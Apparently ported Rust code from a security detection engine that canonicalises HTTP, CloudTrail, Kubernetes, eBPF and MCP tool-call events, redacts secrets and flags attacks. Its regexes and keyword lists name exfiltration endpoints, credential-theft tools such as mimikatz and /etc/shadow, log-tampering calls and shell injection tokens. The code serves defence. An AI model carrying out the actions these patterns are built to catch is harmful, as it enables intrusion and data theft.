// Ported from github.com/divergentlabsxyz/alderson at
// a50e14e5fd0a83da9aae372c83bf3b37ed9cc5ab, rust/aldersond/src/engine.rs.
// Licensed under the Apache License, Version 2.0; see licenses/alderson-APACHE-2.0.txt.
// Changed: JSON objects are read in sorted key order (see `parse_json_sorted`),
// surfaces are `&'static str`, and the OCSF and Envoy test cases are dropped
// with the code they covered.

//! Raw event to canonical text: JSON and HTTP canonicalisation, secret
//! redaction, surface and target detection.

use regex::Regex;

use super::sql_guard::{SqlGuard, head_tail_utf8, parse_json_sorted, truncate_utf8};
use super::waf_lexers::WafLexers;
use super::waf_normalize::{
    has_scanner_ua_token, is_binary_http_body, normalize_body_part, normalize_header_val,
    normalize_rfc3986_safe_path, normalize_url_part_neural,
};

/// The four surfaces the model was trained on.
const SURFACES: [&str; 4] = ["http_waf", "cloud_iam", "host_ebpf", "mcp_agent"];

pub(super) struct CompiledDetectors {
    jwt_re: Regex,
    auth_scheme_re: Regex,
    api_hdr_re: Regex,
    secret_tok_re: Regex,
    kv_secret_re: Regex,
    json_secret_re: Regex,
    pan_re: Regex,
    exploit_meta_re: Regex,
    ssn_re: Regex,
    sql_guard: SqlGuard,
    waf_lexers: WafLexers,
    pub(super) priv_re: Regex,
    pub(super) cloud_tamper_re: Regex,
    pub(super) egress_re: Regex,
    pub(super) denied_re: Regex,
    pub(super) auto_role_re: Regex,
    pub(super) op_re: Regex,
    mcp_re: Regex,
    path_re: Regex,
    pod_re: Regex,
    host_re: Regex,
    res_re: Regex,
}

fn is_luhn_valid(digits: &str) -> bool {
    let b = digits.as_bytes();
    if !(13..=19).contains(&b.len()) || !b.iter().all(|c| c.is_ascii_digit()) {
        return false;
    }
    let mut total = 0u32;
    let mut alt = false;
    for &ch in b.iter().rev() {
        let mut d = (ch - b'0') as u32;
        if alt {
            d *= 2;
            if d > 9 {
                d -= 9;
            }
        }
        total += d;
        alt = !alt;
    }
    total.is_multiple_of(10)
}

fn secret_redaction_tag(key_low: &str) -> &'static str {
    if matches!(
        key_low,
        "credit_card" | "card_number" | "cardnumber" | "cc_num" | "ccnum" | "pan" | "cvv" | "cvc"
    ) {
        "REDACTED_CC"
    } else if matches!(key_low, "ssn" | "social_security") {
        "REDACTED_SSN"
    } else {
        "REDACTED_SECRET"
    }
}

fn header_sort_priority(formatted: &str) -> (u8, &str) {
    let name = formatted.split(':').next().unwrap_or("").trim();
    let prio = if name.eq_ignore_ascii_case("content-type")
        || name.eq_ignore_ascii_case("transfer-encoding")
        || name.eq_ignore_ascii_case("content-length")
    {
        0
    } else if name.eq_ignore_ascii_case("authorization")
        || name.eq_ignore_ascii_case("cookie")
        || name.eq_ignore_ascii_case("user-agent")
        || name.eq_ignore_ascii_case("host")
    {
        1
    } else if name.eq_ignore_ascii_case("referer")
        || name.eq_ignore_ascii_case("origin")
        || name.eq_ignore_ascii_case("x-forwarded-for")
        || name.eq_ignore_ascii_case("x-forwarded-host")
    {
        2
    } else {
        3
    };
    (prio, formatted)
}

impl CompiledDetectors {
    pub(super) fn new() -> Self {
        let sensitive_keys = "password|passwd|pwd2|pwd|pass2|passphrase|pass|client_secret|secret|api_key|apikey|access_token|refresh_token|id_token|auth_token|private_key|credit_card|card_number|cardnumber|cc_num|ccnum|pan|cvv|cvc|social_security|ssn|iban|pin";
        Self {
            jwt_re: Regex::new(r"\beyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\b").unwrap(),
            auth_scheme_re: Regex::new(r"(?i)\b(bearer|basic|token|apikey)\s+([^\s;,\r\n]{8,})").unwrap(),
            api_hdr_re: Regex::new(r"(?i)\b(x-api-key|api-key|x-auth-token|x-access-token):\s*([^\s;,\r\n]{8,})").unwrap(),
            secret_tok_re: Regex::new(r"\b(?:(?:AKIA|ASIA|AGPA|AIDA)[0-9A-Z]{16}|(?:ghp|gho)_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{20,}|sk_(?:live|test)_[A-Za-z0-9]{16,}|sk-[A-Za-z0-9]{20,})\b").unwrap(),
            kv_secret_re: Regex::new(&format!(r"(?i)(^|[&?\s,;=])({})=([^&\r\n\s]*)", sensitive_keys)).unwrap(),
            json_secret_re: Regex::new(&format!(r#"(?i)"({})"\s*:\s*"([^"\r\n]*)""#, sensitive_keys)).unwrap(),
            pan_re: Regex::new(r"\b(?:4\d{3}|5[1-5]\d{2}|3[47]\d{2}|6(?:011|5\d{2}))(?:[ -]?\d{4}){2,3}\b").unwrap(),
            exploit_meta_re: Regex::new(r#"(?i)(?:['"`<>|;$\\{}\[\]()]|\.\.|%00|<nul>|<crlf>|<bad_utf8>|--|/\*|\*/|\b(?:select|union|drop|insert|update|delete|exec|script|javascript|onload|onerror|jndi|ldap|etc/passwd)\b)"#).unwrap(),
            ssn_re: Regex::new(r"\b\d{3}-\d{2}-\d{4}\b").unwrap(),
            sql_guard: SqlGuard::new(),
            waf_lexers: WafLexers::new(),
            priv_re: Regex::new(r"(?i)(?:secretsmanager:|kms:(?:Decrypt|ScheduleKeyDeletion|DisableKey)|sts:AssumeRole|iam:(?:Create|Attach|Put|Add|Update|PassRole|Consent)|cloudtrail:(?:DeleteTrail|StopLogging|UpdateTrail|PutEventSelectors)|guardduty:(?:DeleteDetector|DisassociateFromMasterAccount|UpdateDetector)|config:(?:StopConfigurationRecorder|DeleteConfigurationRecorder)|keyvault|SecretGet|SecretList|AddServicePrincipalCredentials|exec_shell|chmod\s+\+x|sudo\b|/etc/shadow|lsass|mimikatz|export_db|dump_secrets|grant_role|modify_policy)").unwrap(),
            cloud_tamper_re: Regex::new(r"(?i)\bop=(?:cloudtrail:(?:DeleteTrail|StopLogging)|guardduty:(?:DeleteDetector|DisassociateFromMasterAccount)|config:(?:StopConfigurationRecorder|DeleteConfigurationRecorder))\b").unwrap(),
            egress_re: Regex::new(r"(?i)(?:webhook|pastebin|oast\.|interact\.sh|ngrok|burpcollaborator|discord\.com/api/webhooks|transfer\.sh|curl\s+.*https?://|wget\s+.*https?://|http_post|send_email|upload_external|exfil|169\.254\.169\.254|metadata\.google\.internal)").unwrap(),
            denied_re: Regex::new(r"(?i)(?:err=(?:AccessDenied|Unauthorized|Forbidden|Client\.UnauthorizedOperation|InvalidClientTokenId)|status=Failure|code=403|code=401)").unwrap(),
            auto_role_re: Regex::new(r"(?i)(?:ir_automation|responder|backup_verified|datadog|prometheus|healthcheck)").unwrap(),
            op_re: Regex::new(r"\bop=([^\s|]+)").unwrap(),
            mcp_re: Regex::new(r"\bop=mcp:([^:\s|]+)").unwrap(),
            path_re: Regex::new(r"\bpath=([^\s|?]+)").unwrap(),
            pod_re: Regex::new(r"\bpod=([^\s|]+)").unwrap(),
            host_re: Regex::new(r"\bhost=([^\s|]+)").unwrap(),
            res_re: Regex::new(r"\b(?:target|res|resource|vault|role)=([^\s|]+)").unwrap(),
        }
    }

    fn is_syntax_safe_secret(&self, val: &str) -> bool {
        let v = val.trim();
        !v.is_empty() && v.len() <= 4096 && !self.exploit_meta_re.is_match(v)
    }

    pub(super) fn scrub_pii(&self, text: &str) -> String {
        // 1. Syntax-safe form/query KV secrets
        let s1 = self
            .kv_secret_re
            .replace_all(text, |caps: &regex::Captures<'_>| {
                let prefix = &caps[1];
                let key = &caps[2];
                let val = &caps[3];
                if !self.is_syntax_safe_secret(val) {
                    return caps[0].to_string();
                }
                let tag = secret_redaction_tag(&key.to_ascii_lowercase());
                format!("{}{}={}", prefix, key, tag)
            });
        // 2. Syntax-safe JSON KV secrets
        let s2 = self
            .json_secret_re
            .replace_all(&s1, |caps: &regex::Captures<'_>| {
                let key = &caps[1];
                let val = &caps[2];
                if !self.is_syntax_safe_secret(val) {
                    return caps[0].to_string();
                }
                let tag = secret_redaction_tag(&key.to_ascii_lowercase());
                format!(r#""{}":"{}""#, key, tag)
            });
        // 3. Syntax-safe Authorization: Bearer/Basic/Token/ApiKey credentials (preserves exploit payloads like `Bearer ../../../../etc/passwd`)
        let s3 = self
            .auth_scheme_re
            .replace_all(&s2, |caps: &regex::Captures<'_>| {
                let scheme = &caps[1];
                let cred = &caps[2];
                if !self.is_syntax_safe_secret(cred) {
                    return caps[0].to_string();
                }
                let tag = if self.jwt_re.is_match(cred) {
                    "REDACTED_JWT"
                } else {
                    "REDACTED_SECRET"
                };
                format!("{} {}", scheme, tag)
            });
        // 4. Syntax-safe X-Api-Key / Api-Key / X-Auth-Token headers
        let s4 = self
            .api_hdr_re
            .replace_all(&s3, |caps: &regex::Captures<'_>| {
                let hdr = &caps[1];
                let val = &caps[2];
                if !self.is_syntax_safe_secret(val) {
                    return caps[0].to_string();
                }
                format!("{}:REDACTED_SECRET", hdr)
            });
        // 5. Bare JWTs, cloud/SCM/API tokens, SSNs, and Luhn-valid payment cards
        let s5 = self.jwt_re.replace_all(&s4, "REDACTED_JWT");
        let s6 = self.secret_tok_re.replace_all(&s5, "REDACTED_SECRET");
        let s7 = self.ssn_re.replace_all(&s6, "REDACTED_SSN");
        let s8 = self.pan_re.replace_all(&s7, |caps: &regex::Captures<'_>| {
            let raw = &caps[0];
            let digits: String = raw.chars().filter(|c| c.is_ascii_digit()).collect();
            if is_luhn_valid(&digits) {
                "REDACTED_CC".to_string()
            } else {
                raw.to_string()
            }
        });
        s8.into_owned()
    }

    pub(super) fn canonicalize(&self, raw: &str) -> String {
        let trimmed = raw.trim();
        if trimmed.starts_with('{') && trimmed.ends_with('}') {
            let scrubbed = self.scrub_pii(trimmed);
            if let Some(val) = parse_json_sorted(&scrubbed) {
                if let Some(c) = canonicalize_json_value(&val) {
                    if !c.is_empty() {
                        return c;
                    }
                }
            }
            return scrubbed;
        }
        if let Some(first_line) = trimmed.lines().next() {
            let first_t = first_line.trim();
            let parts: Vec<&str> = first_t.split_whitespace().collect();
            let first_low = first_t.to_ascii_lowercase();
            let is_bare_url = parts.len() == 1
                && (first_low.starts_with("http://") || first_low.starts_with("https://"));
            let is_http_req = parts.len() >= 2
                && matches!(
                    parts[0].to_ascii_uppercase().as_str(),
                    "GET"
                        | "POST"
                        | "PUT"
                        | "DELETE"
                        | "PATCH"
                        | "HEAD"
                        | "OPTIONS"
                        | "TRACE"
                        | "CONNECT"
                )
                && (parts
                    .last()
                    .map(|s| s.starts_with("HTTP/"))
                    .unwrap_or(false)
                    || parts[1].starts_with('/')
                    || parts[1].to_ascii_lowercase().starts_with("http://")
                    || parts[1].to_ascii_lowercase().starts_with("https://"));
            if is_http_req || is_bare_url {
                let (method, mut uri) = if is_bare_url {
                    ("GET".to_string(), parts[0].to_string())
                } else {
                    let has_ver = parts.len() >= 3
                        && parts
                            .last()
                            .map(|s| s.starts_with("HTTP/"))
                            .unwrap_or(false);
                    let u = if has_ver {
                        parts[1..parts.len() - 1].join(" ")
                    } else {
                        parts[1..].join(" ")
                    };
                    (parts[0].to_ascii_uppercase(), u)
                };
                let uri_low = uri.to_ascii_lowercase();
                if uri_low.starts_with("http://") || uri_low.starts_with("https://") {
                    if let Some((_, after)) = uri.split_once("://") {
                        uri = match after.split_once('/') {
                            Some((_, rest)) => format!("/{}", rest),
                            None => "/".to_string(),
                        };
                    }
                }
                let (path_raw, query_raw) = match uri.split_once('?') {
                    Some((p, q)) => (p, Some(q)),
                    None => (uri.as_str(), None),
                };
                let path = normalize_rfc3986_safe_path(&head_tail_utf8(
                    &normalize_url_part_neural(path_raw),
                    200,
                ));
                let query = query_raw.map(|q| head_tail_utf8(&normalize_url_part_neural(q), 360));

                let mut hdrs: Vec<String> = Vec::new();
                let mut content_type = String::new();
                let mut content_encoding = String::new();
                let (head_part, body_trimmed) = match trimmed
                    .split_once("\r\n\r\n")
                    .or_else(|| trimmed.split_once("\n\n"))
                {
                    Some((h, b)) => (h, b.trim()),
                    None => (trimmed, ""),
                };
                // Pre-scan headers for smuggling cues (Transfer-Encoding or duplicate Content-Length)
                let mut has_te = false;
                let mut cl_count = 0usize;
                for ln in head_part.lines().skip(1) {
                    if let Some((hn, _)) = ln.split_once(':') {
                        let hnl = hn.trim().to_ascii_lowercase();
                        if hnl == "transfer-encoding" || hnl == "x-original-transfer-encoding" {
                            has_te = true;
                        } else if hnl == "content-length" {
                            cl_count += 1;
                        }
                    }
                }
                let keep_content_length = has_te || cl_count > 1;
                for ln in head_part.lines().skip(1) {
                    if let Some((hn, hv_raw)) = ln.split_once(':') {
                        let hnl = hn.trim().to_ascii_lowercase();
                        let hvs = hv_raw.trim();
                        if hnl == "content-type" {
                            content_type = hvs.to_string();
                        } else if hnl == "content-encoding" {
                            content_encoding = hvs.to_string();
                        }
                        if hnl == "content-length" && keep_content_length {
                            hdrs.push(format!("{}:{}", hn.trim(), truncate_utf8(hvs, 64)));
                        } else if let Some(formatted) = filter_http_header(hn.trim(), hvs) {
                            hdrs.push(formatted);
                        }
                    }
                }
                let mut out = format!("method={} path={}", method, path);
                if let Some(q) = query {
                    if !q.is_empty() {
                        out.push_str(&format!(" query={}", q));
                    }
                }
                if !body_trimmed.is_empty() {
                    if is_binary_http_body(body_trimmed, &content_type, &content_encoding) {
                        out.push_str(&format!(" body=<binary_body len={}>", body_trimmed.len()));
                    } else {
                        let body_cap = head_tail_utf8(body_trimmed, 4096);
                        let norm_b = normalize_body_part(&body_cap, 360);
                        out.push_str(&format!(" body={}", norm_b));
                    }
                }
                if !hdrs.is_empty() {
                    hdrs.sort_by(|a, b| header_sort_priority(a).cmp(&header_sort_priority(b)));
                    hdrs.truncate(4);
                    out.push_str(&format!(" hdr={}", hdrs.join(" ; ")));
                }
                return self.scrub_pii(&out);
            }
        }
        self.scrub_pii(trimmed)
    }

    pub(super) fn detect_surface(&self, canon: &str, hint: &str) -> &'static str {
        if let Some(known) = SURFACES.into_iter().find(|s| *s == hint) {
            return known;
        }
        if canon.starts_with("op=mcp:") || canon.contains(" op=mcp:") {
            return "mcp_agent";
        }
        if canon.starts_with("method=") || canon.contains(" method=") {
            return "http_waf";
        }
        if canon.contains("op=ebpf_")
            || canon.contains("op=process_")
            || canon.contains("op=file_")
            || canon.contains("op=registry_")
            || canon.contains("op=dns_query")
            || canon.contains("bin=")
            || canon.contains("cmd=")
        {
            return "host_ebpf";
        }
        "cloud_iam"
    }

    pub(super) fn extract_target(
        &self,
        canon: &str,
        surface: &str,
        explicit: Option<&str>,
    ) -> String {
        if let Some(t) = explicit {
            if !t.trim().is_empty() {
                return t.trim().to_string();
            }
        }
        if surface == "http_waf" {
            if let Some(c) = self.path_re.captures(canon) {
                return format!("route:{}", truncate_utf8(&c[1], 80));
            }
            return "route:/".to_string();
        }
        if surface == "mcp_agent" {
            if let Some(c) = self.mcp_re.captures(canon) {
                return format!("mcp:{}", truncate_utf8(&c[1], 80));
            }
            return "mcp:default".to_string();
        }
        if surface == "host_ebpf" {
            if let Some(c) = self.pod_re.captures(canon) {
                return format!("pod:{}", truncate_utf8(&c[1], 80));
            }
            if let Some(c) = self.host_re.captures(canon) {
                return format!("host:{}", truncate_utf8(&c[1], 80));
            }
        }
        if let Some(c) = self.res_re.captures(canon) {
            return format!("res:{}", truncate_utf8(&c[1], 80));
        }
        if let Some(c) = self.op_re.captures(canon) {
            let svc = c[1].split(':').next().unwrap_or(&c[1]);
            return format!("svc:{}", svc);
        }
        format!("surface:{}", surface)
    }

    pub(super) fn check_syntax(
        &self,
        raw: &str,
        canon: &str,
        surface: &str,
        route_expected_prose: bool,
    ) -> ([f32; 8], bool, String, bool) {
        self.waf_lexers
            .verify_http_full(&self.sql_guard, raw, canon, surface, route_expected_prose)
    }
}

const HTTP_BOILERPLATE_HEADERS: &[&str] = &[
    "accept",
    "accept-language",
    "accept-encoding",
    "accept-charset",
    "connection",
    "keep-alive",
    "pragma",
    "cache-control",
    "upgrade-insecure-requests",
    "dnt",
    "content-length",
    "sec-fetch-dest",
    "sec-fetch-mode",
    "sec-fetch-site",
    "sec-fetch-user",
    "sec-ch-ua",
    "sec-ch-ua-mobile",
    "sec-ch-ua-platform",
    "sec-ch-ua-arch",
    "sec-ch-ua-bitness",
    "sec-ch-ua-model",
    "sec-ch-ua-full-version",
    "sec-ch-ua-full-version-list",
    "sec-ch-ua-platform-version",
    "sec-gpc",
    "priority",
    "purpose",
    "te",
];

pub(super) fn is_stage15_exempt(raw: &str, canon: &str, pf_score: f32) -> bool {
    // 1. Escalate structured envelopes (`Content-Type: xml/soap/graphql`, and `multipart/form-data`
    //    unless strongly benign `pf_score < -4.5`) — NEVER match `Accept: application/xhtml+xml`!
    let head = truncate_utf8(raw, 1024);
    for ln in head.lines().skip(1) {
        let ls = ln.trim();
        if ls.is_empty() {
            break;
        }
        if let Some((k, v)) = ls.split_once(':') {
            if k.trim().eq_ignore_ascii_case("content-type") {
                let vl = v.to_ascii_lowercase();
                if vl.contains("/xml")
                    || vl.contains("+xml")
                    || vl.contains("soap")
                    || vl.contains("graphql")
                {
                    return true;
                }
                if vl.contains("multipart/form-data") && pf_score >= -4.5 {
                    return true;
                }
            }
        }
    }
    // 2. Always escalate URL path/query containing high-risk injection metacharacters or dotfiles
    //    NOTE: NEVER match `" ... "` truncation ellipses — check explicit `../`, `..\`, `..;`!
    let url_zone = canon
        .split(" body=")
        .next()
        .unwrap_or(canon)
        .split(" hdr=")
        .next()
        .unwrap_or(canon);
    if url_zone
        .bytes()
        .any(|b| matches!(b, b'\'' | b'<' | b'>' | b'`' | b'\\'))
        || url_zone.contains("--")
        || url_zone.contains("${")
        || url_zone.contains("{{")
        || url_zone.contains("%{")
        || url_zone.contains("$(")
        || url_zone.contains("../")
        || url_zone.contains("..\\")
        || url_zone.contains("..;")
        || (url_zone.contains("/.") && !url_zone.contains("/.well-known/"))
        || url_zone.contains("\";")
        || url_zone.contains("/*")
        || url_zone.contains("<!")
        || url_zone.contains("<nul>")
        || url_zone.contains("<crlf>")
    {
        return true;
    }
    // 3. Escalate explicit XML/DTD/template/SQL-hint-comment markers in body
    let c_low = canon.to_ascii_lowercase();
    c_low.contains("<?xml")
        || c_low.contains("<!doctype")
        || c_low.contains("<!entity")
        || c_low.contains("/*!")
        || c_low.contains("${")
        || c_low.contains("{{")
        || c_low.contains("%{")
        || c_low.contains("<script")
        || c_low.contains("';")
        || c_low.contains("\";")
        || c_low.contains("') ")
        || c_low.contains("\") ")
        || c_low.contains(" union ")
}

fn is_standard_browser_ua(val: &str) -> bool {
    val.starts_with("Mozilla/5.0 (")
        && val.len() <= 240
        && !has_scanner_ua_token(val)
        && !val.contains("..")
        && !val.bytes().any(|b| {
            matches!(
                b,
                b'<' | b'>' | b'{' | b'}' | b'$' | b'\'' | b'"' | b'`' | b'|' | b'\\' | b'%' | b'&'
            )
        })
}

fn filter_http_header(name: &str, val: &str) -> Option<String> {
    let low = name.to_ascii_lowercase();
    if val.is_empty() || HTTP_BOILERPLATE_HEADERS.contains(&low.as_str()) {
        return None;
    }
    if low == "user-agent" && is_standard_browser_ua(val) {
        return None;
    }
    if low == "host"
        && val
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b':'))
    {
        return None;
    }
    if low == "cookie" {
        let mut susp: Vec<String> = Vec::new();
        let mut preserve_semi_raw = false;
        for pair in val.split(';') {
            let ps = pair.trim();
            if ps.is_empty() {
                continue;
            }
            let benign = if let Some((ck, cv)) = ps.split_once('=') {
                let ck_s = ck.trim();
                let cv_s = cv.trim();
                !ck_s.is_empty()
                    && ck_s.len() <= 64
                    && cv_s.len() <= 128
                    && !ck_s.contains("..")
                    && !cv_s.contains("..")
                    && ck_s
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
                    && cv_s.bytes().all(|b| {
                        b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b':' | b'-')
                    })
            } else {
                // Bare `;`-separated command/injection segments (e.g. `session=x;id`, `;whoami`) are NOT valid RFC-6265 cookies!
                let psl = ps.to_ascii_lowercase();
                let looks_cmd_tok = matches!(
                    psl.as_str(),
                    "id" | "whoami"
                        | "uname"
                        | "pwd"
                        | "ls"
                        | "cat"
                        | "sh"
                        | "bash"
                        | "env"
                        | "printenv"
                        | "ping"
                        | "curl"
                        | "wget"
                        | "nc"
                        | "sleep"
                        | "echo"
                        | "dir"
                        | "ifconfig"
                        | "ipconfig"
                        | "netstat"
                        | "ps"
                        | "hostname"
                );
                if looks_cmd_tok {
                    preserve_semi_raw = true;
                    false
                } else {
                    ps.len() <= 64
                        && ps
                            .bytes()
                            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
                }
            };
            if !benign {
                if !ps.contains('=') {
                    preserve_semi_raw = true;
                }
                susp.push(normalize_header_val(ps));
            }
        }
        if susp.is_empty() {
            return None;
        }
        let joined = if preserve_semi_raw {
            format!(";{}", susp.join("; "))
        } else {
            susp.join("; ")
        };
        return Some(format!("{}:{}", name, truncate_utf8(&joined, 200)));
    }
    if low == "referer" || low == "origin" {
        let vlow = val.to_ascii_lowercase();
        if vlow.starts_with("http://") || vlow.starts_with("https://") {
            if let Some((_, after)) = val.split_once("://") {
                let path = match after.split_once('/') {
                    Some((_, rest)) if !rest.is_empty() => format!("/{}", rest),
                    _ => return None,
                };
                let dec = normalize_header_val(&path);
                return Some(format!("{}:{}", name, truncate_utf8(&dec, 140)));
            }
        }
    }
    let dec = normalize_header_val(val);
    Some(format!("{}:{}", name, truncate_utf8(&dec, 140)))
}

fn clean_json_str(v: Option<&serde_json::Value>, max_bytes: usize) -> String {
    let raw = match v {
        Some(serde_json::Value::String(s)) => s.clone(),
        Some(serde_json::Value::Number(n)) => n.to_string(),
        Some(serde_json::Value::Bool(b)) => b.to_string(),
        _ => return String::new(),
    };
    let s = raw.split_whitespace().collect::<Vec<_>>().join(" ");
    if s.is_empty() || matches!(s.as_str(), "-" | "null" | "None" | "{}" | "[]") {
        return String::new();
    }
    if s.len() > max_bytes {
        format!("{}...", truncate_utf8(&s, max_bytes))
    } else {
        s
    }
}

fn short_aws_service(s: &str) -> &str {
    s.strip_suffix(".amazonaws.com").unwrap_or(s)
}

fn flatten_json_kv(v: &serde_json::Value, prefix: &str, out: &mut Vec<String>, max_items: usize) {
    if out.len() >= max_items {
        return;
    }
    match v {
        serde_json::Value::Object(map) => {
            for (k, val) in map {
                if out.len() >= max_items {
                    break;
                }
                let key = if prefix.is_empty() {
                    k.clone()
                } else {
                    format!("{}.{}", prefix, k)
                };
                if val.is_object() || val.is_array() {
                    flatten_json_kv(val, &key, out, max_items);
                } else {
                    let cs = clean_json_str(Some(val), 120);
                    if !cs.is_empty() {
                        out.push(format!("{}={}", key, cs));
                    }
                }
            }
        }
        serde_json::Value::Array(arr) => {
            for item in arr.iter().take(3) {
                if out.len() >= max_items {
                    break;
                }
                flatten_json_kv(item, prefix, out, max_items);
            }
        }
        _ => {
            let cs = clean_json_str(Some(v), 120);
            if !cs.is_empty() {
                if prefix.is_empty() {
                    out.push(cs);
                } else {
                    out.push(format!("{}={}", prefix, cs));
                }
            }
        }
    }
}

fn canonicalize_json_value(root: &serde_json::Value) -> Option<String> {
    let mut obj = root.as_object()?;
    if let Some(serde_json::Value::Object(inner)) = obj.get("result") {
        if obj.len() <= 4 {
            obj = inner;
        }
    }
    if let Some(serde_json::Value::Array(recs)) = obj.get("Records") {
        let mut lines = Vec::new();
        for r in recs.iter().take(20) {
            if let Some(c) = canonicalize_json_value(r) {
                lines.push(c);
            }
        }
        if !lines.is_empty() {
            return Some(lines.join("\n"));
        }
    }

    // 1. MCP tool-call telemetry
    let is_mcp_rpc = obj.get("jsonrpc").and_then(|v| v.as_str()) == Some("2.0")
        && obj
            .get("method")
            .and_then(|v| v.as_str())
            .map(|m| {
                m.starts_with("tools/") || m.starts_with("resources/") || m.starts_with("prompts/")
            })
            .unwrap_or(false);
    if is_mcp_rpc
        || obj.contains_key("mcp_server")
        || (obj.contains_key("tool_name")
            && (obj.contains_key("agent_id") || obj.contains_key("arguments")))
    {
        let params = obj.get("params").and_then(|v| v.as_object());
        let server = clean_json_str(
            obj.get("mcp_server")
                .or_else(|| obj.get("server"))
                .or_else(|| params.and_then(|p| p.get("server"))),
            48,
        );
        let tool = clean_json_str(
            obj.get("tool_name")
                .or_else(|| obj.get("tool"))
                .or_else(|| params.and_then(|p| p.get("name")))
                .or_else(|| obj.get("method")),
            64,
        );
        let actor = clean_json_str(obj.get("agent_id").or_else(|| obj.get("actor")), 64);
        let mut args_out = Vec::new();
        if let Some(a) = obj
            .get("arguments")
            .or_else(|| params.and_then(|p| p.get("arguments")))
        {
            flatten_json_kv(a, "", &mut args_out, 8);
        }
        let mut parts = vec![format!(
            "op=mcp:{}:{}",
            if server.is_empty() { "mcp" } else { &server },
            if tool.is_empty() { "call" } else { &tool }
        )];
        if !actor.is_empty() {
            parts.push(format!("actor=Agent/{}", actor));
        }
        if !args_out.is_empty() {
            parts.push(format!("args={}", args_out.join(" ")));
        }
        let res_txt = clean_json_str(
            params
                .and_then(|p| p.get("result").or_else(|| p.get("output")))
                .or_else(|| obj.get("output"))
                .or_else(|| match obj.get("result") {
                    Some(v @ serde_json::Value::String(_)) => Some(v),
                    _ => None,
                }),
            420,
        );
        if !res_txt.is_empty() {
            parts.push(format!("result={}", res_txt));
        }
        return Some(parts.join(" "));
    }

    // 2. AWS CloudTrail
    if obj.contains_key("eventSource") && obj.contains_key("eventName") {
        let svc_raw = clean_json_str(obj.get("eventSource"), 80);
        let svc = short_aws_service(&svc_raw);
        let op = clean_json_str(obj.get("eventName"), 80);
        let full_op = if !svc.is_empty() && !op.is_empty() {
            format!("{}:{}", svc, op)
        } else if !op.is_empty() {
            op
        } else {
            "cloud_api".to_string()
        };
        let err = clean_json_str(obj.get("errorCode"), 64);
        let msg = clean_json_str(obj.get("errorMessage"), 180);
        let status = if err.is_empty() { "Success" } else { "Failure" };
        let uid = obj.get("userIdentity").and_then(|v| v.as_object());
        let utype = clean_json_str(uid.and_then(|u| u.get("type")), 32);
        let mut uname = clean_json_str(
            uid.and_then(|u| {
                u.get("userName")
                    .or_else(|| u.get("arn"))
                    .or_else(|| u.get("principalId"))
            }),
            96,
        );
        if uname.contains("arn:aws:") {
            if let Some(last) = uname.rsplit(':').next() {
                uname = last.to_string();
            }
        }
        let actor = match (utype.is_empty(), uname.is_empty()) {
            (false, false) => format!("{}/{}", utype, uname),
            (false, true) => utype,
            (true, false) => uname,
            (true, true) => String::new(),
        };
        let mfa = uid
            .and_then(|u| u.get("sessionContext"))
            .and_then(|s| s.get("attributes"))
            .and_then(|a| a.get("mfaAuthenticated"))
            .and_then(|v| v.as_str())
            .map(|s| {
                if s.eq_ignore_ascii_case("true") {
                    "1"
                } else {
                    "0"
                }
            })
            .unwrap_or("0");
        let ip = clean_json_str(obj.get("sourceIPAddress"), 48);
        let ua = clean_json_str(obj.get("userAgent"), 100);
        let mut req_kv = Vec::new();
        if let Some(rp) = obj.get("requestParameters") {
            flatten_json_kv(rp, "", &mut req_kv, 8);
        }
        let mut parts = vec![format!("op={}", full_op), format!("status={}", status)];
        if !err.is_empty() {
            parts.push(format!("err={}", err));
        }
        if !actor.is_empty() {
            parts.push(format!("actor={}", actor));
        }
        parts.push(format!("mfa={}", mfa));
        if !ip.is_empty() {
            parts.push(format!("ip={}", ip));
        }
        if !ua.is_empty() {
            parts.push(format!("ua={}", ua));
        }
        if !req_kv.is_empty() {
            parts.push(format!("req={}", req_kv.join(" ")));
        }
        if !msg.is_empty() {
            parts.push(format!("msg={}", msg));
        }
        return Some(parts.join(" "));
    }

    // 3. Kubernetes Audit
    if obj.contains_key("verb") && (obj.contains_key("objectRef") || obj.contains_key("requestURI"))
    {
        let verb = clean_json_str(obj.get("verb"), 32);
        let oref = obj.get("objectRef").and_then(|v| v.as_object());
        let res = clean_json_str(oref.and_then(|r| r.get("resource")), 48);
        let sub = clean_json_str(oref.and_then(|r| r.get("subresource")), 32);
        let res_full = if !sub.is_empty() {
            format!("{}/{}", res, sub)
        } else {
            res
        };
        let ns = clean_json_str(oref.and_then(|r| r.get("namespace")), 48);
        let name = clean_json_str(oref.and_then(|r| r.get("name")), 64);
        let actor = clean_json_str(obj.get("user").and_then(|u| u.get("username")), 80);
        let code = clean_json_str(obj.get("responseStatus").and_then(|r| r.get("code")), 16);
        let mut parts = vec![format!("op=k8s:{}:{}", verb, res_full)];
        if !ns.is_empty() {
            parts.push(format!("ns={}", ns));
        }
        if !name.is_empty() {
            parts.push(format!("target={}", name));
        }
        if !code.is_empty() {
            parts.push(format!("status={}", code));
        }
        if !actor.is_empty() {
            parts.push(format!("actor={}", actor));
        }
        return Some(parts.join(" "));
    }

    // 4. Tetragon eBPF
    for key in [
        "process_exec",
        "process_kprobe",
        "process_exit",
        "process_connect",
    ] {
        if let Some(payload) = obj.get(key).and_then(|v| v.as_object()) {
            let proc = payload.get("process").and_then(|v| v.as_object());
            let bin = clean_json_str(proc.and_then(|p| p.get("binary")), 120);
            let cmd = clean_json_str(proc.and_then(|p| p.get("arguments")), 280);
            let parent = clean_json_str(payload.get("parent").and_then(|p| p.get("binary")), 96);
            let pod = clean_json_str(
                proc.and_then(|p| p.get("pod")).and_then(|p| p.get("name")),
                64,
            );
            let mut parts = vec![format!("op={}", key)];
            if !bin.is_empty() {
                parts.push(format!("bin={}", bin));
            }
            if !cmd.is_empty() {
                parts.push(format!("cmd={}", cmd));
            }
            if !parent.is_empty() {
                parts.push(format!("parent={}", parent));
            }
            if !pod.is_empty() {
                parts.push(format!("pod={}", pod));
            }
            return Some(parts.join(" "));
        }
    }

    // 5. NetFlow JSON
    if obj.contains_key("bytes_in")
        && obj.contains_key("bytes_out")
        && (obj.contains_key("dst_port")
            || obj.contains_key("protocol")
